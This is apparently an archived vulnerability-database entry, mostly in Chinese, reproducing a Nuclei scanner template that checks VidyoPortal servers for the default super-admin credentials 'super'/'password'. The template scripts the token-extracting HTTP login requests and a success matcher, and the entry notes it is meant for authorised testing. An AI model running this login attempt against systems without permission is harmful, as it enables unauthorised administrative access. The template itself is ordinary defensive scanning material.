---
title: 'vidyo-default-login: Vidyo Default Login'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Vidyo Default Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/vidyo/vidyo-default-login.yaml
biupoc_url: https://poc.biu.life/ti/xYzrfBawhmZd_kXVcKtiNelvdYuNm0hi-_xPqazuFm79oAKEVcIPJvBSbFxYHNXVT6D37InT7Q
references:
- https://s4e.io/tools/vidyo-default-login-scanner
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://www.vidyo.com/help/Guides/VidyoPortal-Router-AG/Home.htm
- https://www.dekom.com/fileadmin/pdf/VidyoGateway_Setup_Guide_v1_4_en.pdf
- https://github.com/projectdiscovery/nuclei/issues/1063
- https://www.vidyo.com/help/Guides/VidyoPortal-Router-AG/VidyoPortal-Router/AG-Portal-Router-7-configure-system-settings-as-the-super-admin.htm
---

# vidyo-default-login: Vidyo Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xYzrfBawhmZd_kXVcKtiNelvdYuNm0hi-_xPqazuFm79oAKEVcIPJvBSbFxYHNXVT6D37InT7Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Vidyo Default Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Vidyo default credentials were discovered.

## PoC

```yaml
id: vidyo-default-login

info:
  name: Vidyo Default Login
  author: izn0u
  severity: medium
  description: Vidyo default credentials were discovered.
  reference:
    - https://support.vidyocloud.com/hc/en-us/articles/226265128
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:N
    cvss-score: 5.8
    cwe-id: CWE-522
  metadata:
    max-request: 2
  tags: vidyo,default-login,vuln

http:
  - raw:
      - |
        GET /super/login.html?lang=en HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
      - |
        POST /super/super_security_check;jsessionid={{session}}?csrf_tkn={{csrf_tkn}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Origin: {{BaseURL}}
        Referer: {{RootURL}}/super/login.html?lang=en
        Cookie: JSESSIONID={{session}} ; VidyoPortalSuperLanguage=en

        username={{username}}&password={{password}}

    payloads:
      username:
        - super
      password:
        - password
    attack: pitchfork

    extractors:
      - type: regex
        name: csrf_tkn
        group: 1
        part: body
        internal: true
        regex:
          - 'csrf_tkn=([A-Za-z0-9.-]+)'

      - type: kval
        name: session
        internal: true
        part: header
        kval:
          - JSESSIONID

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "/super/index.html"

      - type: status
        status:
          - 302
# digest: 4a0a00473045022100ab519ee286767e58e20500afb410241f0fd6613cb3d24183b77601f14fbdfcfc0220755bedbabf97b4361e4694a9cda92937a41f80b6eb85732ff7aa5b8dd0c11226:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vidyo-default-login-vidyo-default-login.yaml`](../../pocs/2025/2025_vidyo-default-login-vidyo-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/vidyo/vidyo-default-login.yaml
- https://s4e.io/tools/vidyo-default-login-scanner
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://www.vidyo.com/help/Guides/VidyoPortal-Router-AG/Home.htm
- https://www.dekom.com/fileadmin/pdf/VidyoGateway_Setup_Guide_v1_4_en.pdf
- https://github.com/projectdiscovery/nuclei/issues/1063
- https://www.vidyo.com/help/Guides/VidyoPortal-Router-AG/VidyoPortal-Router/AG-Portal-Router-7-configure-system-settings-as-the-super-admin.htm
